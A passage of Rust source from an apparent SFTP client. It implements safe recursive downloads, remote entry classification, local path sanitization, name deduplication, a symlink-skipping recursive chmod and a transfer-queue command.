    md: russh_sftp::protocol::FileAttributes,
    written: Option<u64>,
) -> Result<russh_sftp::protocol::FileAttributes, String> {
    let untyped = match classify_attrs(&md) {
        Some(kind) => Untyped {
            kind,
            why: None,
            not_a_link: kind != EntryKind::Symlink,
        },
        None => classify_untyped_in(sftp, path, &mut RealFolder::default()).await,
    };
    match untyped.kind {
        EntryKind::File => Ok(md),
        EntryKind::Unknown if untyped.not_a_link && written.is_some() && md.size == written => {
            Ok(md)
        }
        EntryKind::Symlink => Err(format!(
            "{path} is not a regular file (it is a symbolic link)"
        )),
        EntryKind::Dir => Err(format!("{path} is not a regular file (it is a folder)")),
        EntryKind::Other => Err(format!("{path} is not a regular file")),
        EntryKind::Unknown => Err(format!(
            "{path} is not known to be a regular file (the server does not say)"
        )),
    }
}

/// What is at `path`, and its attributes as LSTAT reports them. `Ok(None)`
/// only when the server says there is no such file; a check that failed is an
/// error, never "nothing there". `Unknown` is never a link here: an entry that
/// cannot be told from one is an error too.
pub(crate) async fn remote_entry(
    sftp: &crate::sftp::session::SftpSession,
    path: &str,
) -> Result<Option<(EntryKind, russh_sftp::protocol::FileAttributes)>, String> {
    use russh_sftp::protocol::StatusCode;
    let md = match sftp.symlink_metadata(path).await {
        Ok(md) => md,
        Err(e) if sftp_status(&e, &[StatusCode::NoSuchFile]) => return Ok(None),
        Err(e) => {
            return Err(format!(
                "{path} could not be checked on the server ({})",
                sftp_error_detail(e)
            ))
        }
    };
    if let Some(kind) = classify_attrs(&md) {
        return Ok(Some((kind, md)));
    }
    let untyped = classify_untyped_in(sftp, path, &mut RealFolder::default()).await;
    if untyped.kind == EntryKind::Unknown && !untyped.not_a_link {
        // It may be a link, and nothing may be written through one unasked.
        return Err(format!(
            "{path} could not be checked on the server ({})",
            untyped.why.unwrap_or_default()
        ));
    }
    Ok(Some((untyped.kind, md)))
}

/// What LSTAT says `path` is (`None` when nothing is there), with
/// [`classify_untyped`] for a server that leaves the type bits out.
pub(crate) async fn lstat_kind(
    sftp: &crate::sftp::session::SftpSession,
    path: &str,
) -> Option<EntryKind> {
    let md = sftp.symlink_metadata(path).await.ok()?;
    Some(match classify_attrs(&md) {
        Some(kind) => kind,
        None => classify_untyped(sftp, path).await.0,
    })
}

/// Whether a READLINK error means "this is not a link": OpenSSH's
/// sftp-server answers readlink(2)'s EINVAL with SSH_FX_BAD_MESSAGE (its
/// `errno_to_portable`). "Failure" and "no such file" used to count too, but
/// a server that answers every READLINK with "failure" says the same of a
/// link - those, like "unsupported", leave it to [`resolves_to_itself`].
fn readlink_says_not_a_link(e: &russh_sftp::client::error::Error) -> bool {
    sftp_status(e, &[russh_sftp::protocol::StatusCode::BadMessage])
}

/// Whether `path` opens as a folder (following a link, like STAT); see
/// [`folder_probe_kind`].
async fn probe_folder(sftp: &crate::sftp::session::SftpSession, path: &str) -> EntryKind {
    folder_probe_kind(sftp.read_dir(path).await.map(drop))
}

/// What opening an entry as a folder showed: `Dir`; `File` only when the
/// server answered that it is not a folder (OpenSSH's sftp-server maps
/// opendir(3)'s ENOTDIR to SSH_FX_NO_SUCH_FILE, other servers say
/// "failure"); anything else - refused, unsupported, a lost connection - is
/// `Unknown`, so a recursive change of that root is refused and such an
/// entry is left alone.
fn folder_probe_kind(outcome: Result<(), russh_sftp::client::error::Error>) -> EntryKind {
    use russh_sftp::protocol::StatusCode;
    match outcome {
        Ok(()) => EntryKind::Dir,
        Err(e) if sftp_status(&e, &[StatusCode::NoSuchFile, StatusCode::Failure]) => {
            EntryKind::File
        }
        Err(_) => EntryKind::Unknown,
    }
}

/// Whether an SFTP error is a status reply with one of `codes`.
pub(crate) fn sftp_status(
    e: &russh_sftp::client::error::Error,
    codes: &[russh_sftp::protocol::StatusCode],
) -> bool {
    matches!(e, russh_sftp::client::error::Error::Status(status) if codes.contains(&status.status_code))
}

/// `dir` + `/` + `name` as the server spells paths.
fn join_remote(dir: &str, name: &str) -> String {
    format!("{}/{}", dir.trim_end_matches('/'), name)
}

/// Human-readable notes about what a walk skipped or could not do. Capped so
/// a pathological tree (thousands of links, thousands of unreadable folders)
/// cannot turn the command's result into a megabyte of text; the number
/// hidden is kept.
#[derive(Debug, Default)]
struct Notes {
    items: Vec<String>,
    total: usize,
}

impl Notes {
    const KEEP: usize = 25;

    fn push(&mut self, note: impl Into<String>) {
        self.total += 1;
        if self.items.len() < Self::KEEP {
            self.items.push(note.into());
        }
    }

    fn extend(&mut self, other: Notes) {
        self.total += other.total.saturating_sub(other.items.len());
        for note in other.items {
            self.push(note);
        }
    }

    fn into_vec(self) -> Vec<String> {
        let hidden = self.total - self.items.len();
        let mut notes = self.items;
        if hidden > 0 {
            notes.push(format!("...and {hidden} more"));
        }
        notes
    }

    /// [`Self::into_vec`] without giving the notes up.
    fn to_vec(&self) -> Vec<String> {
        Notes {
            items: self.items.clone(),
            total: self.total,
        }
        .into_vec()
    }
}

/// Depth (directory levels below the folder the user picked) a recursive
/// download descends. Real trees are nowhere near it; a server that answers
/// every listing with yet another subdirectory is cut off here instead of
/// recursing until the path outgrows the server.
const DOWNLOAD_MAX_DEPTH: usize = 64;
/// Entries (files, folders and links - everything a listing returns) one
/// folder download may walk. Bounds the work, memory and queued rows a hostile
/// or runaway tree can cost; the cap is an error, not a silent truncation.
const DOWNLOAD_MAX_ENTRIES: usize = 10_000;

/// The result of walking a remote folder for download: nothing here has
/// touched the local filesystem yet, so a walk that fails or hits a cap leaves
/// nothing behind.
#[derive(Debug, Default)]
struct DownloadPlan {
    /// Local sub-directories to create (the picked folder itself first,
    /// parents before children).
    dirs: Vec<PlannedDir>,
    files: Vec<PlannedFile>,
    notes: Notes,
    left_out: usize,
}

/// A local folder a download plan creates.
#[derive(Debug, Clone, PartialEq)]
struct PlannedDir {
    /// The server's path to the folder.
    remote: String,
    /// Sanitized components below the destination.
    rel: Vec<String>,
}

#[derive(Debug, Clone, PartialEq)]
struct PlannedFile {
    /// The server's path to the file.
    remote: String,
    /// Sanitized components below the destination, file name last.
    rel: Vec<String>,
    size: u64,
}

/// Walk `remote_root` through `list` and plan its download (A7-16 / A6-06).
/// `root_name` is the already-sanitized local name of the folder itself.
///
/// - Entries are classified from their listing attributes; symlinks are
///   skipped (reported, never followed or stat'd), so a dangling link no
///   longer aborts the whole folder and a link to a directory can neither be
///   copied twice nor loop.
/// - A folder BELOW the root that cannot be listed is a note, not a failure of
///   the batch. The picked root itself failing to list is an error: there is
///   nothing to download.
/// - Depth is capped at [`DOWNLOAD_MAX_DEPTH`] (deeper folders are skipped
///   with a note) and the entries walked at [`DOWNLOAD_MAX_ENTRIES`] (an
///   error: the user should download such a tree in parts).
/// - Names that cannot be used locally (`..`, separators, drive letters,
///   device names) are skipped, never flattened into a writable name.
async fn plan_download<L, LF>(
    remote_root: &str,
    root_name: &str,
    mut list: L,
) -> Result<DownloadPlan, String>
where
    L: FnMut(String) -> LF,
    LF: Future<Output = Result<Vec<ListedEntry>, String>>,
{
    let mut plan = DownloadPlan::default();
    plan.dirs.push(PlannedDir {
        remote: remote_root.to_string(),
        rel: vec![root_name.to_string()],
    });
    // Iterative on purpose: an explicit stack has no recursion depth to
    // overflow, whatever the server sends.
    let mut stack: Vec<(String, Vec<String>)> =
        vec![(remote_root.to_string(), vec![root_name.to_string()])];
    let mut seen = 0usize;
    while let Some((dir, rel)) = stack.pop() {
        let listing = match list(dir.clone()).await {
            Ok(listing) => listing,
            // The folder the user PICKED (the only entry whose `rel` is just
            // its own name): there is nothing to download and nothing to show
            // for it. As a note the caller would still create an empty local
            // folder and answer "ok, 0 added", so the item fails instead.
            Err(e) if rel.len() == 1 => return Err(format!("list {dir}: {e}")),
            Err(e) => {
                plan.notes
                    .push(format!("skipped {dir}: it could not be listed ({e})"));
                continue;
            }
        };
        for entry in listing {
            seen += 1;
            if seen > DOWNLOAD_MAX_ENTRIES {
                return Err(format!(
                    "{remote_root} holds more than {DOWNLOAD_MAX_ENTRIES} entries - \
                     download it in smaller parts (one sub-folder at a time)."
                ));
            }
            let remote = join_remote(&dir, &entry.name);
            match entry.kind {
                EntryKind::Symlink => {
                    plan.notes
                        .push(format!("skipped {remote}: symbolic links are not followed"));
                    continue;
                }
                EntryKind::Other => {
                    plan.notes
                        .push(format!("skipped {remote}: not a regular file or folder"));
                    continue;
                }
                EntryKind::Unknown => {
                    plan.notes
                        .push(unknown_kind_note(&remote, entry.why.as_deref()));
                    continue;
                }
                EntryKind::File | EntryKind::Dir => {}
            }
            let Some(safe) = sanitize_remote_name(&entry.name) else {
                plan.notes.push(format!(
                    "skipped {remote}: its name cannot be used as a local file name"
                ));
                continue;
            };
            let mut child_rel = rel.clone();
            child_rel.push(safe);
            if entry.kind == EntryKind::File {
                plan.files.push(PlannedFile {
                    remote,
                    rel: child_rel,
                    size: entry.size,
                });
            } else if child_rel.len() > DOWNLOAD_MAX_DEPTH + 1 {
                plan.notes.push(format!(
                    "skipped {remote}: nested deeper than {DOWNLOAD_MAX_DEPTH} levels"
                ));
            } else {
                plan.dirs.push(PlannedDir {
                    remote: remote.clone(),
                    rel: child_rel.clone(),
                });
                stack.push((remote, child_rel));
            }
        }
    }
    Ok(plan)
}

/// "skipped <remote>: ..." for an entry whose type could not be settled,
/// with the reason when there is one (a failed LSTAT used to be reported as
/// "the server does not say", hiding the cause).
fn unknown_kind_note(remote: &str, why: Option<&str>) -> String {
    match why {
        Some(why) => {
            format!("skipped {remote}: could not tell whether it is a file or a folder ({why})")
        }
        None => {
            format!("skipped {remote}: the server does not say whether it is a file or a folder")
        }
    }
}

/// Everything about the items of one `sftp_queue_add` call that is not a path.
struct ItemCtx {
    session_id: String,
    server_name: String,
    on_exists: OnExists,
    preserve_ts: bool,
    /// Not sent with a folder that has them. What the user picked is not looked at.
    leave_out: LeaveOut,
}

impl ItemCtx {
    fn job(&self, kind: JobKind, local: &std::path::Path, remote: &str, size: u64) -> QueuedItem {
        QueuedItem {
            kind,
            session_id: self.session_id.clone(),
            server_name: self.server_name.clone(),
            local_path: local.display().to_string(),
            remote_path: remote.to_string(),
            size,
            target: None,
            on_exists: self.on_exists,
            agreed: None,
            // Honoured for downloads too: the queue stamps the remote mtime
            // onto the finished file (A7-36).
            preserve_ts: Some(self.preserve_ts),
        }
    }

    fn download(&self, remote: &str, local: PathBuf, size: u64) -> QueuedItem {
        self.job(JobKind::Download, &local, remote, size)
    }

    fn upload(&self, local: &std::path::Path, remote: &str, size: u64) -> QueuedItem {
        self.job(JobKind::Upload, local, remote, size)
    }
}

/// One expanded download item: the jobs to queue plus what was skipped.
#[derive(Default)]
struct ExpandedDownload {
    items: Vec<QueuedItem>,
    /// The folders that are new here and get no file, neither in them nor below them.
    folders: Vec<String>,
    notes: Notes,
    left_out: usize,
}

/// `root` + `rel`, each component re-checked by [`safe_join_under`] so a
/// regression in the sanitizer still cannot produce a path outside `root`.
fn join_local(root: &std::path::Path, rel: &[String]) -> Option<PathBuf> {
    let mut path = root.to_path_buf();
    for part in rel {
        path = safe_join_under(root, &path, part)?;
    }
    Some(path)
}

/// Expand one remote path the user picked into download jobs: a file becomes
/// one, a folder is walked (see [`plan_download`]) and its local directories
/// are created - only after the whole walk succeeded, and each re-anchored at
/// its canonical path so a symlink planted locally cannot carry the download
/// out of the destination.
///
/// `root` is the canonicalized user-chosen destination; every local path
/// queued here is verified to stay under it. Only the picked root is `stat`ed
/// (and therefore followed, if it is a link: the user chose it); everything
/// below it comes from the listings.
///
/// Test-only: `sftp_queue_add` runs the two halves itself
/// ([`prepare_download`] for every item first, then [`materialize_download`])
/// so one failing item cannot leave local folders behind for the others.
/// (Its tests need the unix-only in-process SFTP server.)
#[cfg(all(test, unix))]
async fn expand_download(
    sftp: &crate::sftp::session::SftpSession,
    remote: &str,
    root: &std::path::Path,
    ctx: &ItemCtx,
) -> Result<ExpandedDownload, String> {
    expand_download_with(sftp, remote, root, ctx, &SensitiveLocations::current()).await
}

/// [`expand_download`] with the sensitive locations given.
#[cfg(all(test, unix))]
async fn expand_download_with(
    sftp: &crate::sftp::session::SftpSession,
    remote: &str,
    root: &std::path::Path,
    ctx: &ItemCtx,
    sensitive: &SensitiveLocations,
) -> Result<ExpandedDownload, String> {
    let prepared = prepare_download(sftp, remote, &ctx.leave_out).await?;
    let mut out = ExpandedDownload::default();
    if let Some(why) = materialize_download(prepared, root, ctx, sensitive, &mut out) {
        out.notes.push(why);
    }
    Ok(out)
}

/// What one picked remote path turned out to be, before anything local
/// exists for it.
enum Prepared {
    /// One file: the server's path, its size and the local name to give it.
    File {
        remote: String,
        size: u64,
        name: String,
    },
    /// A folder and its walk.
    Folder(DownloadPlan),
    /// Nothing to download, and why.
    Skip(String),
}

/// The remote half of [`expand_download`]: STAT the picked path, settle what
/// it is (the STAT alone used to decide, so on a server that leaves the type
/// bits out a folder was queued as one file) and walk it if it is a folder.
/// Touches nothing locally.
async fn prepare_download(
    sftp: &crate::sftp::session::SftpSession,
    remote: &str,
    leave_out: &LeaveOut,
) -> Result<Prepared, String> {
    let md = sftp
        .metadata(remote)
        .await
        .map_err(|e| format!("stat {remote}: {}", sftp_error_detail(e)))?;
    match picked_root_kind(sftp, remote, &md).await {
        // A link the user picked is followed (STAT follows it), so a picked
        // path is never reported as one; a file it is.
        EntryKind::File | EntryKind::Symlink => {
            // The name comes from the user-picked remote path (not a ReadDir
            // entry), but is sanitized anyway - the path string still
            // originates from the server's view of the filesystem.
            let name = remote.rsplit('/').next().unwrap_or("file");
            Ok(Prepared::File {
                remote: remote.to_string(),
                size: md.size.unwrap_or(0),
                name: name.to_string(),
            })
        }
        EntryKind::Dir => {
            let raw_dir = remote.rsplit('/').next().unwrap_or("dir");
            let Some(root_name) = sanitize_remote_name(raw_dir) else {
                log::warn!(
                    "[sshspan-sftp] skipping download dir {remote}: unsafe local name {raw_dir:?}"
                );
                return Ok(Prepared::Skip(format!(
                    "skipped {remote}: {raw_dir:?} cannot be used as a local folder name"
                )));
            };
            // What is left out is no part of the walk: it does not count for its limit either.
            let left_out = std::sync::atomic::AtomicUsize::new(0);
            let count = &left_out;
            let list = |dir: String| async move {
                let mut entries = list_remote_dir(sftp, &dir).await?;
                let all = entries.len();
                entries.retain(|entry| !leave_out.has(&entry.name));
                count.fetch_add(all - entries.len(), Ordering::SeqCst);
                Ok(entries)
            };
            let mut plan = plan_download(remote, &root_name, list).await?;
            plan.left_out = left_out.into_inner();
            Ok(Prepared::Folder(plan))
        }
        // Reading a FIFO blocks the server until a writer appears.
        EntryKind::Other => Ok(Prepared::Skip(format!(
            "skipped {remote}: not a regular file or folder"
        ))),
        EntryKind::Unknown => Err(format!(
            "Could not tell whether {remote} is a file or a folder (the server does not say), \
             so it was not queued."
        )),
    }
}

/// The local half of [`expand_download`]: create the folders a prepared
/// download needs and turn it into jobs. `root` is the canonical destination.
/// Every FOLDER is checked in full (see [`derived_local_refusal`]) - a
/// refused one is not created and nothing below it is queued - and resolved
/// once it exists; a FILE is then judged by that resolved folder and its own
/// name, without touching the disk (see [`file_write_refusal`]). `Some(reason)`
/// when NOTHING can be made for the item - its file or its folder itself is
/// refused, or it was skipped - so a batch reports it as that item's error
/// rather than as "queued: 0".
fn materialize_download(
    prepared: Prepared,
    root: &std::path::Path,
    ctx: &ItemCtx,
    sensitive: &SensitiveLocations,
    out: &mut ExpandedDownload,
) -> Option<String> {
    let plan = match prepared {
        Prepared::Skip(note) => return Some(note),
        Prepared::File { remote, size, name } => {
            let Some(local) = safe_join_under(root, root, &name) else {
                log::warn!(
                    "[sshspan-sftp] skipping download of {remote}: unsafe local name {name:?}"
                );
                return Some(format!(
                    "skipped {remote}: {name:?} cannot be used as a local file name"
                ));
            };
            if let Some(why) = derived_local_refusal_under(root, root, &local, sensitive) {
                return Some(format!("skipped {remote}: {why}"));
            }
            out.items.push(ctx.download(&remote, local, size));
            return None;
        }
        Prepared::Folder(plan) => plan,
    };
    // The picked folder itself (always the first entry) refused: nothing
    // at all is made for this item.
    if let Some(root_dir) = plan.dirs.first() {
        let refused = match join_local(root, &root_dir.rel) {
            Some(path) => derived_local_refusal_under(root, root, &path, sensitive),
            None => Some("its name cannot be used as a local folder name".to_string()),
        };
        if let Some(why) = refused {
            return Some(format!("skipped {}: {why}", root_dir.remote));
        }
    }
    out.notes.extend(plan.notes);
    out.left_out = plan.left_out;

    // The walk is within its caps; now (and only now) touch the disk.
    // `made`: each folder created, with its resolved path.
    let mut made: std::collections::HashMap<PathBuf, PathBuf> = std::collections::HashMap::new();
    let mut new: Vec<PathBuf> = Vec::new();
    let mut rejected: Vec<PathBuf> = Vec::new();
    for dir in &plan.dirs {
        let Some(path) = join_local(root, &dir.rel) else {
            continue;
        };
        if rejected.iter().any(|r| path.starts_with(r)) {
            continue;
        }
        if let Some(why) = derived_local_refusal_under(root, root, &path, sensitive) {
            out.notes.push(format!(
                "skipped {} and everything in it: {why}",
                dir.remote
            ));
            rejected.push(path);
            continue;
        }
        let was_there = path.exists();
        let created = std::fs::create_dir_all(&path);
        // create_dir_all may have been steered through a symlinked directory
        // (planted locally, or created by another queued job): re-anchor at
        // the canonical path and refuse anything that leaves the destination.
        let real = canonical(&path)
            .ok()
            .filter(|real| super::path_starts_with(real, root));
        match (created, real) {
            (Ok(()), Some(real)) => {
                if !was_there {
                    new.push(path.clone());
                }
                made.insert(path, real);
            }
            _ => {
                log::warn!(
                    "[sshspan-sftp] skipping download dir {}: could not be created under {}",
                    path.display(),
                    root.display()
                );
                out.notes.push(format!(
                    "skipped {}: could not be created locally",
                    path.display()
                ));
                rejected.push(path);
            }
        }
    }
    for file in plan.files {
        let Some(path) = join_local(root, &file.rel) else {
            continue;
        };
        if rejected.iter().any(|r| path.starts_with(r)) {
            continue;
        }
        match file_write_refusal(&path, &made, sensitive) {
            Some(why) => out.notes.push(format!("skipped {}: {why}", file.remote)),
            None => out.items.push(ctx.download(&file.remote, path, file.size)),
        }
    }
    let mut with_files = std::collections::HashSet::new();
    for item in &out.items {
        let above = std::path::Path::new(&item.local_path).ancestors().skip(1);
        for dir in above {
            if !with_files.insert(dir) {
                break; // and so are those above it
            }
        }
    }
    let lone = new.iter().filter(|dir| !with_files.contains(dir.as_path()));
    out.folders
        .extend(lone.map(|dir| dir.display().to_string()));
    None
}

/// Why a file of a folder download must not be written, judged without
/// touching the disk: its folder was checked in full and resolved when it was
/// made (`made`: folder -> resolved folder), so the file's resolved path is
/// that folder plus the file's own name. (A link already sitting at the
/// file's path is never written through: the queue follows only a link that the user
/// was asked about.)
fn file_write_refusal(
    path: &std::path::Path,
    made: &std::collections::HashMap<PathBuf, PathBuf>,
    sensitive: &SensitiveLocations,
) -> Option<String> {
    let real_dir = path.parent().and_then(|dir| made.get(dir));
    let (Some(real_dir), Some(name)) = (real_dir, path.file_name()) else {
        return Some("its folder could not be created locally".to_string());
    };
    if !name.to_str().is_some_and(is_plain_local_name) {
        return Some(
            "its local path would not be a plain file name inside the destination folder"
                .to_string(),
        );
    }
    sensitive
        .path_refusal(path, &real_dir.join(name), LocalAccess::Write)
        .map(str::to_string)
}

/// Give every download of one `sftp_queue_add` batch a local path no other job
/// of the batch writes to (A7-57). Two remote names can map to ONE local path:
/// `back:up` and `back_up` both sanitize to `back_up`, and `README` / `readme`
/// are the same file on a case-insensitive filesystem. The queue runs such jobs
/// one after the other, and the second would find its name taken. So the later
/// job is renamed `name (1).ext` (then `(2)`...), and each
/// rename is reported.
///
/// Case is folded on EVERY platform: whether the destination is
/// case-insensitive cannot be told from the OS (a Linux download folder can be
/// exFAT, NTFS or an SMB share; macOS volumes default to case-insensitive). On
/// a genuinely case-sensitive disk this renames one of two distinct files, a
/// visible and reported cost, where the alternative is silently losing one.
fn dedupe_local_targets(items: &mut [QueuedItem]) -> Vec<String> {
    let key = |path: &str| path.to_lowercase();
    let mut taken: std::collections::HashSet<String> = std::collections::HashSet::new();
    let mut notes = Vec::new();
    for item in items.iter_mut().filter(|i| i.kind == JobKind::Download) {
        if taken.insert(key(&item.local_path)) {
            continue;
        }
        let original = item.local_path.clone();
        let renamed = (1u32..)
            .map(|n| tfq::numbered(JobKind::Download, &original, n))
            .find(|candidate| taken.insert(key(candidate)))
            .expect("an unbounded counter always yields a free name");
        notes.push(format!(
            "{original} was saved as {renamed}: another download of this batch has the same local name"
        ));
        item.local_path = renamed;
        // The settings do not mean a file that has this name, which nobody has chosen.
        item.on_exists = item.on_exists.once_used();
    }
    notes
}

/// What a recursive chmod did.
#[derive(Debug, Default)]
struct ChmodOutcome {
    changed: u32,
    failed: Notes,
    skipped_links: u32,
}

/// Depth a recursive chmod descends (see [`DOWNLOAD_MAX_DEPTH`]).
const CHMOD_MAX_DEPTH: usize = 64;
/// Entries a recursive chmod walks. Far above the download cap because the
/// walk keeps nothing but a counter, but still bounded: a hostile server can
/// invent an endless tree.
const CHMOD_MAX_ENTRIES: usize = 200_000;

/// Apply `apply` to every entry below `root` (A7-20), parent before children
/// so a directory made searchable is searchable by the time the walk
/// descends. Symlinks are SKIPPED: SETSTAT follows a link, so chmod'ing one
/// changes its target - a link to a directory would receive a file mode and
/// lose its search bit, a link out of the tree would change files outside it.
/// (GNU `chmod -R` skips them for the same reason.) A refused entry or an
/// unlistable folder is recorded and the walk goes on, instead of stopping at
/// the first error and leaving a half-applied tree with no account of what
/// changed. `apply` gets each entry's kind (see [`chmod_path`] for what it
/// does with it). `root` itself is the caller's business.
///
/// `root_real` is the REALPATH `root` had when it was classified as a folder;
/// `verify(dir, real)` says whether a folder still resolves to its `real`
/// ([`still_resolves_to`]). It is asked before a folder is listed and right
/// before each change in it: a folder (or an ancestor) another user swapped
/// for a link stops the walk in that folder, and is recorded.
async fn chmod_walk<L, LF, A, AF, V, VF>(
    root: &str,
    root_real: &str,
    mut list: L,
    mut apply: A,
    mut verify: V,
    apply_files: bool,
    apply_dirs: bool,
) -> ChmodOutcome
where
    L: FnMut(String) -> LF,
    LF: Future<Output = Result<Vec<ListedEntry>, String>>,
    A: FnMut(String, EntryKind) -> AF,
    AF: Future<Output = Result<(), String>>,
    V: FnMut(String, String) -> VF,
    VF: Future<Output = Result<(), String>>,
{
    let mut out = ChmodOutcome::default();
    let mut stack: Vec<(String, usize, String)> =
        vec![(root.to_string(), 0, root_real.to_string())];
    let mut seen = 0usize;
    'walk: while let Some((dir, depth, real)) = stack.pop() {
        if let Err(e) = verify(dir.clone(), real.clone()).await {
            out.failed.push(e);
            continue;
        }
        let listing = match list(dir.clone()).await {
            Ok(listing) => listing,
            Err(e) => {
                out.failed.push(format!("{dir}: {e}"));
                continue;
            }
        };
        for entry in listing {
            seen += 1;
            if seen > CHMOD_MAX_ENTRIES {
                out.failed.push(format!(
                    "stopped after {CHMOD_MAX_ENTRIES} entries; the rest was not changed"
                ));
                break 'walk;
            }
            let child = join_remote(&dir, &entry.name);
            let wanted = match entry.kind {
                EntryKind::Symlink => {
                    out.skipped_links += 1;
                    continue;
                }
                EntryKind::Unknown => {
                    out.failed.push(match &entry.why {
                        Some(why) => format!(
                            "{child}: not changed (could not tell whether it is a file or a folder: {why})"
                        ),
                        None => format!(
                            "{child}: not changed (the server does not say whether it is a file or a folder)"
                        ),
                    });
                    continue;
                }
                EntryKind::Dir => apply_dirs,
                EntryKind::File | EntryKind::Other => apply_files,
            };
            if entry.kind == EntryKind::Dir && depth >= CHMOD_MAX_DEPTH {
                out.failed.push(format!(
                    "{child}: not changed (nested deeper than {CHMOD_MAX_DEPTH} levels)"
                ));
                continue;
            }
            if wanted {
                // Right before the change: the folder is still the one that
                // was classified, so `child` is inside it.
                if let Err(e) = verify(dir.clone(), real.clone()).await {
                    out.failed.push(e);
                    continue 'walk;
                }
                match apply(child.clone(), entry.kind).await {
                    Ok(()) => out.changed += 1,
                    Err(e) => out.failed.push(e),
                }
            }
            if entry.kind == EntryKind::Dir {
                let child_real = join_remote(&real, &entry.name);
                stack.push((child, depth + 1, child_real));
            }
        }
    }
    out
}

/// Add transfers to the background queue. `items` is a list of
/// `{local, remote}` pairs plus a direction; directories are expanded
/// recursively. Requires a destination directory for downloads.
/// `paused` in the answer: the files wait for Resume.
#[tauri::command]
pub async fn sftp_queue_add(
    app: AppHandle,
    session_id: String,
    direction: String,             // "upload" | "download"
    items: Vec<serde_json::Value>, // [{local, remote}] - remote for downloads may be a dir
    dest_dir: Option<String>,      // local dir for downloads
    preserve_ts: Option<bool>,     // keep the source mtime: remote on uploads, local on downloads
    paused: Option<bool>,          // add only, do not start
) -> CmdResult<serde_json::Value> {
    require_unlocked(&app)?;
    // Parse explicitly and reject anything else.
    //
    // This used to be `if direction == "upload" { Upload } else { Download }`,
    // with an `if !matches!(kind, Upload | Download)` guard after it. That
    // guard could never fire - `kind` was only ever one of those two - so the
    // "unsupported direction" error was dead code, and every unrecognised
    // value (a typo, a renamed constant, anything a compromised renderer
    // sends) silently became a DOWNLOAD instead of an error.
    //
    // It granted no capability the renderer did not already have by simply
    // sending "download", so this is fail-open in shape rather than a
    // privilege issue. It is still the wrong default for an untrusted input:
    // unrecognised should mean refused. ServerCopy is enqueued via
    // `sftp_server_copy`, never here, so it is not accepted either.
    let kind = match direction.as_str() {
        "upload" => JobKind::Upload,
        "download" => JobKind::Download,
        other => {
            return Err(CmdError(format!(
                "unsupported transfer direction {other:?}; expected \"upload\" or \"download\"."
            )))
        }
    };
    let server_name = server_name_of(&app, &session_id)?;
    // All that a lock of the vault takes away, before anything is waited for: the files of a
    // folder that is still being read at the lock go on like those in the list.
    let hold = paused.unwrap_or(false);
    let collecting = tfq::collecting(&app, vec![session_id.clone()], hold);
    let browse = sftp_from_session(&app, &session_id);
    // The protected locations are resolved once for the whole batch
    // (filesystem work, off the async runtime).
    let sensitive = tokio::task::spawn_blocking(SensitiveLocations::current)
        .await
        .map_err(|e| CmdError(format!("Could not prepare the transfer: {e}")))?;
    let preserve_ts = preserve_ts.unwrap_or(false);

    let ctx = ItemCtx {
        session_id,
        server_name,
        on_exists: tfq::choice_in_settings(&app, kind),
        preserve_ts,
        leave_out: LeaveOut::in_settings(&app),
    };
    let mut expansion = match kind {
        JobKind::Upload => {
            // A local walk of possibly thousands of files: a blocking task.
            let sensitive = Arc::clone(&sensitive);
            tokio::task::spawn_blocking(move || expand_upload_batch(&items, &ctx, &sensitive))
                .await
                .map_err(|e| CmdError(format!("Could not prepare the upload: {e}")))?
        }
        JobKind::Download => {
            let sftp = browse.as_ref().map_err(|e| CmdError(e.0.clone()))?;
            let dest = dest_dir
                .map(PathBuf::from)
                .unwrap_or_else(crate::sftp::edit_temp_dir);
            // Renderer-supplied destination: run the same app-data/system
            // gate the single-file download uses (plus the write deny-list),
            // BEFORE any directory is created - dest_dir must not be able to
            // aim the batch at the vault directory or at `~/.ssh`.
            validate_sftp_local_path_with(&dest.to_string_lossy(), LocalAccess::Write, &sensitive)?;
            expand_download_batch(sftp, &items, &dest, ctx, Arc::clone(&sensitive))
                .await
                .map_err(CmdError)?
        }
        // ServerCopy never reaches here (guarded above).
        JobKind::ServerCopy => unreachable!("guarded above"),
    };

    // Every item failed: the call fails, with each item's reason.
    if let Some(failure) = batch_failure(&expansion.outcomes) {
        return Err(CmdError(failure));
    }
    let jobs = std::mem::take(&mut expansion.jobs);
    let count = jobs.len();
    if count > 0 || !expansion.folders.is_empty() {
        tfq::enqueue_more(&app, jobs, &collecting).map_err(CmdError)?;
    }
    let mut made = std::mem::take(&mut expansion.made);
    let (folders, notes) = (&expansion.folders, &mut expansion.notes);
    match browse {
        Ok(sftp) => {
            let q = app.state::<tfq::TransferQueue>();
            made.extend(
                create_folders(&q, &collecting, &sftp, folders, "Upload", notes)
                    .await
                    .map_err(|why| CmdError(why.into()))?,
            );
        }
        Err(CmdError(why)) => {
            for (local, _) in folders {
                notes.push(format!("skipped {local}: {why}"));
            }
        }
    }
    // Things the expansion skipped (symbolic links, unreadable folders, names
    // that cannot be used locally, renamed collisions). Always present; an
    // empty array means a clean expansion.
    let warnings = expansion.warnings();
    Ok(serde_json::json!({
        "ok": true, "added": count, "folders": made, "paused": collecting.holds(),
        "leftOut": expansion.left_out, "warnings": warnings, "items": expansion.outcomes,
    }))
}

/// Create the folders of an upload or a "Send to" that no file brings along ([`LoneFolder`]), but
/// not while the files of its `collection` are on hold: nothing happens on the server before
/// Resume, and the queue cannot hold a folder. Those that are new now; `notes` says of the others
/// why they are missing, and that `action` creates them. An error after Cancel all, as in
/// [`tfq::enqueue_more`].
async fn create_folders(
    q: &tfq::TransferQueue,
    collection: &tfq::Collection,
    sftp: &crate::sftp::session::SftpSession,
    folders: &[LoneFolder],
    action: &str,
    notes: &mut Notes,
) -> Result<Vec<String>, &'static str> {
    use russh_sftp::client::error::Error;
    let mut made = Vec::new();
    let mut missing: Vec<String> = Vec::new();
    for (at, (local, remote)) in folders.iter().enumerate() {
        if missing.iter().any(|above| remote.starts_with(above)) {
            continue;
        }
        let why = if collection.holds() {
            format!(
                "it has no files to send, and only files can wait in the queue. {action} creates \
                 the folder."
            )
        } else {
            let mut silent = false;
            let is_new = match sftp.create_dir(remote).await {
                Ok(()) => Ok(true),
                Err(Error::Status(_)) => create_refused_folder(sftp, remote).await,
                Err(e) => {
                    silent = true;
                    let why = sftp_error_detail(e);
                    Err(format!("no answer from the server ({why})"))
                }
            };
            // That took a while, and the user can have cancelled all.
            q.still_wanted(collection)?;
            match is_new {
                Ok(true) => {
                    made.push(remote.clone());
                    continue;
                }
                Ok(false) => continue,
                // Each of the others would wait for an answer as long.
                Err(why) if silent => {
                    let others = match folders.len() - at - 1 {
                        0 => String::new(),
                        n => format!(" and {n} more"),
                    };
                    notes.push(format!("skipped {local}{others}: {why}"));
                    break;
                }
                Err(why) => why,
            }
        };
        notes.push(format!("skipped {local}: {why}"));
